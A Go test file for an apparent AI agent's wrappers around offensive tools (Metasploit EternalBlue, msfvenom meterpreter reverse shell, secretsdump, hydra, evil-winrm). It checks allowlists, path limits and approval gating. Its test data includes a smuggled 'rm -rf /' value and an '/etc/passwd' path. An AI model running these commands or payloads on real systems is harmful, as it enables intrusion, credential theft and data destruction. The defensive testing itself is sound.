package tools

// Tier 3 heavy: wrapper determinism (msf module paths, venom enums, hydra
// thread caps, /task-only file paths), the registration gate (heavy tools
// exist only under the heavy image), and the asklist that covers every
// heavy argv prefix.

import (
	"strings"
	"testing"

	"github.com/IloveSinigang666/zerqon/internal/policy"
)

func policyRulesFor(t *testing.T, rules []policy.Rule) *policy.Rules {
	t.Helper()
	return policy.NewRules(rules, nil)
}

// sampleArgsFor returns the minimal valid structured args per heavy tool
// so the asklist coverage test can build each tool's real argv.
func sampleArgsFor(name string) []byte {
	switch name {
	case "msf_run":
		return []byte(`{"module":"exploit/x/y"}`)
	case "msf_venom":
		return []byte(`{"payload":"a/b/c","format":"exe","lhost":"h","lport":4444,"out":"p.exe"}`)
	case "nxc_sweep":
		return []byte(`{"protocol":"smb","hosts":["h"]}`)
	case "impacket":
		return []byte(`{"script":"secretsdump.py"}`)
	case "winrm_shell":
		return []byte(`{"host":"h","username":"u","command":"whoami"}`)
	case "hydra_spray":
		return []byte(`{"target":"h","service":"ssh","username":"u","pass_file":"/task/p.txt"}`)
	case "hash_lookup":
		return []byte(`{"hashes":["$6$a"]}`)
	case "crack_hash":
		return []byte(`{"hashes":["$6$a"],"wordlist":"/task/w.txt"}`)
	case "mitm_flow":
		return []byte(`{"flows_file":"/task/c.flows"}`)
	case "pivot":
		return []byte(`{"tool":"chisel","args":["client","h:1234"]}`)
	case "responder":
		return []byte(`{}`)
	case "ad_certipy":
		return []byte(`{"args":["find","-u","user@corp.local","-p","p"]}`)
	case "ad_bloodhound":
		return []byte(`{"domain":"corp.local","username":"u"}`)
	}
	return []byte(`{}`)
}

func TestMSFRunBuild(t *testing.T) {
	argv := build(t, MSFRun{}, `{"module":"exploit/windows/smb/ms17_010_eternalblue","options":{"RHOSTS":"10.0.0.5","LHOST":"10.0.0.1"}}`)
	// rc script: use module; set options; run; exit.
	rc := argv[len(argv)-1]
	for _, want := range []string{"use exploit/windows/smb/ms17_010_eternalblue", "set RHOSTS 10.0.0.5", "set LHOST 10.0.0.1", "run; exit"} {
		if !strings.Contains(rc, want) {
			t.Fatalf("rc script missing %q: %s", want, rc)
		}
	}
	if argv[0] != "msfconsole" || !contains(argv, "-q", "-x") {
		t.Fatalf("argv shape: %v", argv)
	}
	// Module path allowlist.
	if _, err := (MSFRun{}).BuildCommand([]byte(`{"module":"exploit/x; rm -rf /"}`)); err == nil {
		t.Fatal("shell metacharacters in module accepted")
	}
	// Option names are validated too.
	if _, err := (MSFRun{}).BuildCommand([]byte(`{"module":"exploit/x","options":{"bad name":"v"}}`)); err == nil {
		t.Fatal("invalid option name accepted")
	}
}

func TestMSFVenomBuild(t *testing.T) {
	argv := build(t, MSFVenom{}, `{"payload":"windows/x64/meterpreter/reverse_tcp","format":"exe","lhost":"10.0.0.1","lport":4444,"out":"p.exe"}`)
	if !contains(argv, "-p windows/x64/meterpreter/reverse_tcp", "-f exe", "LHOST=10.0.0.1", "LPORT=4444", "-o /task/p.exe") {
		t.Fatalf("argv: %v", argv)
	}
	if _, err := (MSFVenom{}).BuildCommand([]byte(`{"payload":"x","format":"exe","lhost":"h","lport":4444,"out":"/etc/p"}`)); err == nil {
		t.Fatal("path traversal in out accepted")
	}
	if _, err := (MSFVenom{}).BuildCommand([]byte(`{"payload":"x","format":"bash","lhost":"h","lport":4444,"out":"p"}`)); err == nil {
		t.Fatal("bad format accepted")
	}
}

func TestNXCSweepBuild(t *testing.T) {
	argv := build(t, NXCSweep{}, `{"protocol":"smb","hosts":["10.0.0.5","dc.corp.local"],"username":"admin","password":"P@ss'w0rd!","extra":["--shares"]}`)
	if argv[0] != "netexec" || argv[1] != "smb" {
		t.Fatalf("argv shape: %v", argv)
	}
	got := strings.Join(argv, "\x00")
	if !strings.Contains(got, "10.0.0.5") || !strings.Contains(got, "-u") || !strings.Contains(got, "--shares") {
		t.Fatalf("hosts/auth/extra missing: %v", argv)
	}
	// Passwords may contain anything (direct argv, no shell) but are capped.
	long := strings.Repeat("x", 300)
	if _, err := (NXCSweep{}).BuildCommand([]byte(`{"protocol":"smb","hosts":["h"],"password":"` + long + `"}`)); err == nil {
		t.Fatal("over-cap password accepted")
	}
	if _, err := (NXCSweep{}).BuildCommand([]byte(`{"protocol":"smb","hosts":["h"],"username":"admin"}`)); err != nil {
		t.Fatalf("no-password sweep rejected: %v", err)
	}
}

func TestImpacketAndWinRM(t *testing.T) {
	argv := build(t, ImpacketTool{}, `{"script":"secretsdump.py","args":["-just-dc","corp/admin@10.0.0.5"]}`)
	if argv[0] != "secretsdump.py" || !contains(argv, "-just-dc") {
		t.Fatalf("argv: %v", argv)
	}
	if _, err := (ImpacketTool{}).BuildCommand([]byte(`{"script":"AddUser.py"}`)); err == nil {
		t.Fatal("non-allowlisted impacket script accepted")
	}
	// winrm_shell pipes the command via stdin, quoted.
	argv = build(t, WinRMShell{}, `{"host":"10.0.0.5","username":"admin","password":"p'w","command":"whoami /all"}`)
	script := argv[2]
	if !strings.Contains(script, "evil-winrm -i '10.0.0.5' -u 'admin' -p 'p'\\''w'") {
		t.Fatalf("quoting wrong: %s", script)
	}
	if !strings.Contains(script, "printf '%s\\n' 'whoami /all'") {
		t.Fatalf("stdin pipe missing: %s", script)
	}
}

func TestHydraSprayAndTaskPaths(t *testing.T) {
	argv := build(t, HydraSpray{}, `{"target":"10.0.0.5","service":"ssh","username":"admin","pass_file":"/task/pw.txt"}`)
	script := argv[2]
	if !strings.Contains(script, "-t 4") {
		t.Fatal("thread cap missing")
	}
	if !strings.Contains(script, "-l 'admin' -P '/task/pw.txt'") {
		t.Fatalf("login/pass wiring: %s", script)
	}
	// Files must live in /task.
	if _, err := (HydraSpray{}).BuildCommand([]byte(`{"target":"h","service":"ssh","username":"a","pass_file":"/etc/passwd"}`)); err == nil {
		t.Fatal("non-/task wordlist accepted")
	}
	if _, err := (HydraSpray{}).BuildCommand([]byte(`{"target":"h","service":"smbnat"}`)); err == nil {
		t.Fatal("non-allowlisted service accepted")
	}
}

func TestHashLookupShowOnly(t *testing.T) {
	argv := build(t, HashLookup{}, `{"hashes":["$6$abc...","$2y$10$..."]}`)
	script := argv[2]
	if !strings.Contains(script, "john --show /tmp/h.txt") {
		t.Fatalf("show mode: %s", script)
	}
	if strings.Contains(script, "--wordlist") {
		t.Fatal("hash_lookup must never crack")
	}
}

func TestHeavyRegistrationGate(t *testing.T) {
	t.Setenv("ZERQON_WORKER_IMAGE", "zerqon-worker:dev")
	reg, err := ChatKit()
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := reg.Get("msf_run"); ok {
		t.Fatal("heavy tool registered under the standard image")
	}
	t.Setenv("ZERQON_WORKER_IMAGE", "zerqon-worker-heavy:dev")
	if !HeavyImageSelected() {
		t.Fatal("heavy selection missed")
	}
	reg2, err := ChatKit()
	if err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"msf_run", "msf_venom", "nxc_sweep", "impacket", "winrm_shell", "hydra_spray", "hash_lookup", "mitm_flow", "pivot", "responder"} {
		if _, ok := reg2.Get(name); !ok {
			t.Fatalf("heavy tool %s missing under the heavy image", name)
		}
	}
	if e, _ := reg2.Get("msf_run"); e.Tool.Risk() != RiskDestructive {
		t.Fatal("msf_run must be RiskDestructive")
	}
}

// Every heavy tool except hash_lookup must sit on the asklist - a wrapper
// added to heavyTools without an ask rule fails here. hash_lookup is the
// deliberate exemption: it is the safe show-only path (never cracks).
func TestAsklistCoversAllHeavyTools(t *testing.T) {
	rules := policyRulesFor(t, policy.DefaultAsklist())
	for _, tool := range heavyTools {
		if tool.Name() == "hash_lookup" {
			continue
		}
		cb, ok := tool.(CommandBuilder)
		if !ok {
			t.Fatalf("%s is not a CommandBuilder", tool.Name())
		}
		argv, err := cb.BuildCommand(sampleArgsFor(tool.Name()))
		if err != nil {
			t.Fatalf("%s: %v", tool.Name(), err)
		}
		m := rules.Match(&policy.Call{Tool: tool.Name(), Command: argv})
		if m == nil || m.Action != policy.ActionAsk {
			t.Fatalf("heavy tool %s (argv %v) is not ask-gated", tool.Name(), argv)
		}
	}
}
